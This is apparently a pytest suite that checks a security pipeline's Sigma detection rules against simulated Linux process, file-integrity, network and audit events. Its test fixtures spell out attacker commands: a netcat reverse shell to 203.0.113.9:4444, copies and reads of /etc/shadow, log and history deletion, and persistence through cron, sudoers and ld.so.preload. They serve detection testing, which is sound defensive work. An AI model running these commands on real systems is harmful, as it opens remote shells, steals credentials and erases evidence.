"""Sigma rules compile through the VYREX pipeline and match real telemetry shapes.

No services are needed: events go through the same Detector the service runs. The one test that
reads a database runs when TIMESCALE_TEST_DSN is set (scripts/test-live.sh intel).
"""
import os
import sys
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
import yaml

HERE = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(HERE))
import correlate  # noqa: E402
import db  # noqa: E402
import matcher  # noqa: E402
import sigma_eval as se  # noqa: E402

RULES = HERE / "rules"
T0 = datetime(2026, 12, 20, 1, 0, tzinfo=timezone.utc)
# Rules that cannot run, and what they need. A new entry here is a decision, not an accident.
UNSUPPORTED = {
    "lnx_auditd_exploit_cve_2026_31431_af_alg_socket_creation.yml": "raw syscall arguments",
    "lnx_auditd_clean_disable_dmesg_logs_via_syslog.yml": "raw syscall arguments",
    "lnx_auditd_network_service_scanning.yml": "audit field key",
    "lnx_auditd_susp_c2_commands.yml": "audit field key",
    "lnx_auth_exploit_cve_2021_4034_pwnkit_lpe.yml": "log source",
    "lnx_exploit_cve_2022_27999_cve_2022_27800.yml": "log source",
    "lnx_sshd_exploit_cve_2018_15473.yml": "log source",
    "lnx_sshd_exploit_cve_2023_2283_libssh_authentication_bypass.yml": "log source",
    "lnx_sudo_exploit_cve_2019_14287.yml": "log source",
    "web_lnx_exploit_cve_2025_31324_sap_netviewer_webshell.yml": "log source",
    "web_lnx_exploit_cve_2025_31324_sap_netviewer_webshell_uploaded.yml": "log source",
    "net_connection_lnx_crypto_mining_indicators.yml": "DestinationHostname",
    "net_connection_lnx_domain_localtonet_tunnel.yml": "DestinationHostname",
    "net_connection_lnx_ngrok_tunnel.yml": "DestinationHostname",
    "proc_creation_lnx_omigod_scx_runasprovider_executescript.yml": "LogonId",
    "proc_creation_lnx_omigod_scx_runasprovider_executeshellcommand.yml": "LogonId",
}


def all_rules():
    return sorted(RULES.rglob("*.yml"))


@pytest.fixture(scope="module")
def rules():
    return se.load_rules(RULES)[0]


def feed(rules, events, host="h1", step=1.0):
    """Run events through a fresh detector; returns it with the rules fired per event."""
    d, fired = se.Detector(rules), []
    for i, e in enumerate(events):
        t = T0 + timedelta(seconds=i * step)
        fired.append({Path(r["file"]).name: r["meta"].get("level") for r in
                      d.feed(uuid.uuid4(), e["kind"], host, t, t, e["payload"]) if "x_correlation" not in r["meta"]})
    return d, fired


def test_every_rule_compiles_or_is_a_known_unsupported_one():
    why = {f.name: w for f in all_rules() if (w := se.compile_rule(f.read_text())[2]) != "ok"}
    assert set(why) == set(UNSUPPORTED)
    for name, need in UNSUPPORTED.items():
        assert need in why[name], why[name]


def test_rule_ids_are_unique_and_every_rule_names_a_technique_or_tactic():
    metas = [yaml.safe_load(f.read_text()) for f in all_rules()]
    ids = [m["id"] for m in metas]
    assert len(ids) == len(set(ids))
    rids = [r["rid"] for r in se.load_rules(RULES)[0]]
    assert len(rids) == len(set(rids)), "two rules would share findings"
    assert not [m["title"] for m in metas if not any(str(t).startswith("attack.") for t in m.get("tags", []))
                and "x_domain" not in m and "author" in m and m["author"] == "VYREX"]


def test_tuning_names_existing_rules_and_gives_a_reason():
    for line in (RULES / "tuning.txt").read_text().splitlines():
        if line and not line.startswith("#"):
            rule, level = line.split("#")[0].split()
            assert (RULES / rule).exists(), rule
            assert level in ("off", "informational", "low", "medium", "high", "critical")
            assert len(line.split("#", 1)[1].strip()) > 10
    by_file = {r["file"]: r for r in se.load_rules(RULES)[0]}
    assert by_file["sigmahq/linux/process_creation/proc_creation_lnx_nohup.yml"]["meta"]["level"] == "low"
    assert not [f for f in by_file if "cve_2024_3094_sshd_child" in f]


def rule_of(text):
    test, kinds, why = se.compile_rule(text)
    assert why == "ok", why
    return test, kinds


def sigma(detection, category="process_creation", product="linux", level="high"):
    return yaml.safe_dump({"title": "t", "id": str(uuid.uuid4()), "level": level,
                           "logsource": {"product": product, "category": category}, "detection": detection})


def test_initiated_true_means_an_outbound_flow():
    test, kinds = rule_of(sigma({"sel": {"Initiated": "true", "DestinationPort": 4444}, "condition": "sel"}, "network_connection"))
    assert kinds == {"network_flow", "audit_event"}
    assert test(matcher.View("network_flow", "h", {"direction": "outbound", "remote_port": 4444}))
    assert not test(matcher.View("network_flow", "h", {"direction": "inbound", "remote_port": 4444}))


def test_a_file_rule_that_names_the_program_needs_the_event_that_knows_it():
    test, _ = rule_of(sigma({"sel": {"TargetFilename|startswith": "/etc/cron"}, "known": {"Image|endswith": "/dpkg"},
                             "condition": "sel and not known"}, "file_event"))
    assert test(matcher.View("audit_event", "h", {"path": "/etc/cron.d/x", "change": "created", "exe": "/usr/bin/vim"}))
    assert not test(matcher.View("audit_event", "h", {"path": "/etc/cron.d/x", "change": "created", "exe": "/usr/bin/dpkg"}))
    assert not test(matcher.View("fim_event", "h", {"path": "/etc/cron.d/x", "change": "created"}))


def test_an_auditd_rule_runs_on_the_agents_own_events():
    test, _ = rule_of("""
title: t
id: 0d9a3c2e-0000-4000-8000-000000000002
logsource: {product: linux, service: auditd}
detection:
  sel: {type: EXECVE, a0: cat, a1|contains: shadow}
  condition: sel
""")
    ev = {"exe": "/usr/bin/cat", "cmdline": "cat /etc/shadow", "argv": ["cat", "/etc/shadow"]}
    assert test(matcher.View("process_event", "h", ev))
    assert not test(matcher.View("process_event", "h", {**ev, "argv": ["cat", "/etc/hosts"]}))


def test_low_rules_skip_the_systems_own_work_and_others_do_not():
    det = {"sel": {"CommandLine": "uname -a"}, "condition": "sel"}
    banner = matcher.View("process_event", "h", {"cmdline": "uname -a", "lineage": "systemd/sshd/run-parts/dash"})
    daemon = matcher.View("process_event", "h", {"cmdline": "uname -a", "exe": "/usr/sbin/sshd"})
    by_hand = matcher.View("process_event", "h", {"cmdline": "uname -a", "lineage": "systemd/sshd/bash"})
    low, high = rule_of(sigma(det, level="low"))[0], rule_of(sigma(det, level="high"))[0]
    assert [low(v) for v in (banner, daemon, by_hand)] == [False, False, True]
    assert [high(v) for v in (banner, daemon, by_hand)] == [True, True, True]


def test_one_finding_per_host_rule_and_subject_with_event_times(rules):
    d, _ = feed(rules, [proc("cat /etc/shadow", "/usr/bin/cat"), proc("cat /etc/shadow", "/usr/bin/cat"),
                        proc("cat /etc/shadow /etc/passwd", "/usr/bin/cat")])
    fs = [f for f in d.drain() if "cred_store_cmd" in f["evidence"]["rule_file"]]
    assert len(fs) == 2 and len({f["fingerprint"] for f in fs}) == 2
    f = next(f for f in fs if f["evidence"]["subject"] == "cat /etc/shadow")
    assert (f["severity"], f["domain"], f["evidence"]["matches"]) == ("MEDIUM", "endpoint", 2)
    assert f["evidence"]["first_event_at"] == T0.isoformat()
    assert f["evidence"]["last_event_at"] == (T0 + timedelta(seconds=1)).isoformat()
    assert d.drain() == [], "unchanged groups are not written again"


def test_a_rule_that_matches_everything_stays_bounded(rules):
    d, _ = feed(rules, [proc(f"cat /etc/shadow {i}", "/usr/bin/cat") for i in range(60)], step=0.1)
    fs = [f for f in d.drain() if "cred_store_cmd" in f["evidence"]["rule_file"]]
    assert len(fs) == se._SUBJECTS_PER_HOST + 1
    assert sum(f["evidence"]["matches"] for f in fs) == 60, "nothing is lost, only grouped"


def test_network_findings_keep_their_pre_item_49_fingerprint(rules):
    d, _ = feed(rules, [flow("203.0.113.9", 4444)])
    (f,) = [f for f in d.drain() if f["evidence"]["rule_file"] == "vyrex/susp_egress.yml"]
    assert f["fingerprint"] == db.fp("sigma", "h1", "network", "sigma.6b1c2d3e", "203.0.113.9", 4444)
    assert f["port"] == 4444 and f["evidence"]["remote_ip"] == "203.0.113.9"


def test_an_integrity_event_repeating_an_audit_event_is_not_reported_twice(rules):
    audit = {"kind": "audit_event", "payload": {"action": "file_create", "change": "created", "path": "/etc/init.d/nginx",
                                                "exe": "/usr/bin/dpkg", "lineage": "systemd/bash/apt-get/dpkg"}}
    _, fired = feed(rules, [audit, fim("/etc/init.d/nginx"), fim("/etc/init.d/other")])
    assert not fired[0] and not fired[1]
    assert "fim_boot_scripts.yml" in fired[2]


def test_weak_signals_need_three_rules_and_three_programs(rules):
    def low(cmd, exe):
        e = proc(cmd, exe)
        e["payload"].update(session=7, lineage="systemd/sshd/bash")
        return e
    one = [low("uname -a", "/usr/bin/uname")]
    assert not feed(rules, one)[0].correlations()
    several = [low("uname -a", "/usr/bin/uname"), low("ip addr", "/usr/bin/ip"), low("systemctl list-units", "/usr/bin/systemctl")]
    ((rule, c),) = feed(rules, several)[0].correlations()
    f = se.correlation_finding(rule, c)
    assert rule is se.WEAK and f["severity"] == "MEDIUM" and len(f["evidence"]["commands"]) == 3
    health = [low("df -h", "/usr/bin/df"), low("free -m", "/usr/bin/free"), low("uptime", "/usr/bin/uptime")]
    assert not feed(rules, health)[0].correlations(), "a health check is not a chain of discovery"
    assert not feed(rules, several, step=400)[0].correlations(), "spread over twenty minutes they are not a cluster"


def test_clusters_are_per_session_and_maximal():
    rows = [(t, "h", s, f"p{t}", f"c{t}") for s in (1, 2) for t in range(0, 50, 10)]
    out = correlate.clusters(rows, span=25, need=3)
    assert [(c["session"], len(c["times"])) for c in out] == [(1, 5), (2, 5)]
    assert not correlate.clusters([(0, "h", None, "a", ""), (1, "h", None, "b", ""), (2, "h", None, "c", "")], 25, 3)


def test_memory_is_released_after_an_hour(rules):
    d, _ = feed(rules, [proc("cat /etc/shadow", "/usr/bin/cat"), flow("203.0.113.9", 4444)], step=7200)
    d.prune()
    assert {k[0] for k in d.groups} >= {"vyrex/susp_egress.yml"} and not [k for k in d.groups if "cred_" in k[0]]


# ------------------------------------------------------------------ telemetry-shaped fixtures --
def proc(cmd, exe, parent="sshd", parent_exe="/usr/sbin/sshd"):
    return {"kind": "process_event", "payload": {"action": "exec", "pid": 4242, "ppid": 10,
            "name": exe.rsplit("/", 1)[-1], "cmdline": cmd, "exe": exe, "cwd": "/root",
            "user": "root", "uid": 0, "parent_name": parent, "parent_exe": parent_exe}}


def fim(path, change="created", mode="0644"):
    return {"kind": "fim_event", "payload": {"path": path, "change": change, "mode": mode}}


def flow(ip, port):
    return {"kind": "network_flow", "payload": {"proto": "tcp", "direction": "outbound",
            "local_ip": "10.0.0.5", "local_port": 40000, "remote_ip": ip, "remote_port": port}}


def audit(action, exe, **more):
    return {"kind": "audit_event", "payload": {"action": action, "exe": exe, "success": True, "pid": 4242, **more}}


# (event, rule files that must fire on it). Commands follow Atomic Red Team / common usage,
# not the rule text.
POSITIVE = [
    (proc("cp /etc/shadow /tmp/s.bak", "/usr/bin/cp"), {"proc_creation_lnx_cp_passwd_or_shadow_tmp.yml"}),
    (proc("chattr -i /etc/resolv.conf", "/usr/bin/chattr"), {"proc_creation_lnx_chattr_immutable_removal.yml"}),
    (proc("rm -rf /var/log/messages", "/usr/bin/rm"), {"proc_creation_lnx_clear_logs.yml"}),
    (proc("rm /root/.bash_history", "/usr/bin/rm"), {"proc_creation_lnx_susp_history_delete.yml"}),
    (proc("nc 203.0.113.9 4444 -e /bin/bash", "/usr/bin/nc"), {"proc_creation_lnx_netcat_reverse_shell.yml"}),
    (proc("/tmp/payload", "/tmp/payload"), {"proc_creation_lnx_susp_execution_tmp_folder.yml"}),
    (fim("/etc/cron.d/persist"), {"file_event_lnx_susp_cron_file_created.yml"}),
    (fim("/root/.ssh/authorized_keys", "modified", "0600"), {"fim_ssh_authorized_keys.yml"}),
    (fim("/usr/local/bin/helper", "attr", "4755"), {"fim_setuid_setgid.yml"}),
    (fim("/etc/systemd/system/art.service"), {"fim_systemd_unit.yml"}),
    (fim("/etc/ld.so.preload", "modified"), {"fim_ld_preload.yml"}),
    (fim("/etc/sudoers", "modified", "0440"), {"fim_sudoers.yml"}),
    (fim("/etc/sudoers.d/90-art"), {"fim_sudoers.yml"}),
    (fim("/tmp/evilBinary", "attr", "4755"), {"fim_setuid_setgid.yml"}),   # FIM_SETID_PATHS (item 51)
    (flow("203.0.113.9", 4444), {"susp_egress.yml", "net_connection_lnx_susp_malware_callback_port.yml"}),
    (audit("raw_socket", "/usr/bin/python3.11", family="inet"), {"net_raw_socket.yml"}),
    (audit("raw_socket", "/dev/shm/.x", family="packet"), {"net_raw_socket.yml"}),
    (audit("raw_socket", "/usr/sbin/unknownd", family="packet"), {"net_raw_socket_tool.yml"}),
    (audit("bpf_load", "/usr/local/bin/x"), {"evade_bpf_load.yml"}),
    (audit("file_write", "/usr/bin/tee", path="/etc/hosts", change="modified"), {"impact_hosts_file.yml"}),
    (audit("connect", "/usr/bin/python3.11", remote_ip="8.8.8.8", remote_port=445), {"net_lan_service_internet.yml"}),
]
# Routine administration that no rule at level medium or above may flag.
BENIGN = [
    proc("ls -la /srv", "/usr/bin/ls"), proc("apt-get update", "/usr/bin/apt-get"),
    proc("systemctl status nginx", "/usr/bin/systemctl"), proc("tar czf /backup/srv.tgz /srv", "/usr/bin/tar"),
    proc("python3 /opt/app/manage.py migrate", "/usr/bin/python3"),
    proc("curl -fsS https://repo.internal/health", "/usr/bin/curl"),
    fim("/etc/hostname", "modified"), fim("/etc/sudo_logsrvd.conf", "modified"), fim("/usr/bin/vim.basic", "modified", "0755"),
    flow("10.0.0.20", 5432),
    audit("raw_socket", "/usr/lib/systemd/systemd-networkd", family="packet"), audit("raw_socket", "/usr/bin/ping", family="inet"),
    audit("raw_socket", "/usr/sbin/tcpdump", family="packet"),   # LOW: context, not an alarm
    audit("bpf_load", "/usr/lib/systemd/systemd"), audit("bpf_load", "/usr/bin/runc"),
    audit("connect", "/usr/bin/smbclient", remote_ip="192.168.1.9", remote_port=445),
    proc("find /srv -user john -name 'a*'", "/usr/bin/find"),
]


def test_fixtures_fire_the_expected_rules_and_routine_admin_stays_quiet(rules):
    for ev, want in POSITIVE:
        _, (got,) = feed(rules, [ev])
        assert want <= set(got), f"{ev['payload']} missed by {want - set(got)}"
    for ev in BENIGN:
        _, (got,) = feed(rules, [ev])
        loud = {r: s for r, s in got.items() if s not in ("low", "informational")}
        assert not loud, f"benign {ev['payload']} flagged by {loud}"


def test_a_failed_store_does_not_lose_the_finding(monkeypatch):
    now = datetime.now(timezone.utc)
    e = proc("cat /etc/shadow", "/usr/bin/cat")
    row = {"event_id": "e1", "kind": e["kind"], "host_id": "h", "collected_at": now, "ingested_at": now, "payload": e["payload"]}

    def new_events(_ts, _lookback, seen):
        if "e1" not in seen:
            yield row
            seen["e1"] = now
    stored, down = [], [True]

    def upsert(_pg, f):
        if down[0]:
            raise ConnectionError("database restarting")
        stored.append(f)
    monkeypatch.setattr(db, "new_events", new_events)
    monkeypatch.setattr(db, "ensure_asset", lambda *_: None)
    monkeypatch.setattr(db, "upsert_finding", upsert)
    monkeypatch.setitem(se._state, "rules", None)
    monkeypatch.setattr(se.site_rules, "effective", lambda _pg, base, _root: base)          # no rules of its own
    with pytest.raises(ConnectionError):
        se.run(None, None, "15m")
    down[0] = False
    assert se.run(None, None, "15m") > 0 and stored
    stored.clear()
    assert se.run(None, None, "15m") == 0 and not stored, "and once stored it is not stored again"


@pytest.mark.skipif(not os.getenv("TIMESCALE_TEST_DSN"), reason="TIMESCALE_TEST_DSN not set (scripts/test-live.sh intel)")
def test_each_event_is_read_once_and_a_late_one_is_not_lost():
    ts = db.connect(os.environ["TIMESCALE_TEST_DSN"])
    with ts.cursor() as cur:
        cur.execute("CREATE TEMP TABLE telemetry_raw (ingested_at timestamptz, collected_at timestamptz, event_id uuid,"
                    " host_id text, agent_id text, kind text, payload jsonb)")

        def add(minutes):
            cur.execute("INSERT INTO telemetry_raw VALUES (now() - %s * interval '1 minute', now(), gen_random_uuid(), 'h', 'a', 'process_event', '{}')",
                        (minutes,))
        seen = {}
        for m in (60, 5, 1):
            add(m)
        assert len(list(db.new_events(ts, "15m", seen))) == 2
        assert not list(db.new_events(ts, "15m", seen))
        add(10)   # reached the store after the pass that covered its ingest time
        assert len(list(db.new_events(ts, "15m", seen))) == 1
        assert len(list(db.new_events(ts, None, {}))) == 4
    ts.close()
